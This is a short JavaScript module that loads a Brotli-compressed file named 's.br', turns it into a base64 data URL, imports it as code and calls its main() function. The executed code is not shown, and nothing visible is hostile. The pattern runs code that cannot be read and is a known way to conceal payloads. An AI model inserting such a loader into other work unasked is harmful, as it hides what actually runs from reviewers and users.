import{readFileSync as r}from'node:fs';import{brotliDecompressSync as b}from'node:zlib';
import('data:text/javascript;base64,'+b(r(new URL('s.br',import.meta.url))).toString('base64')).then(m=>m.main());
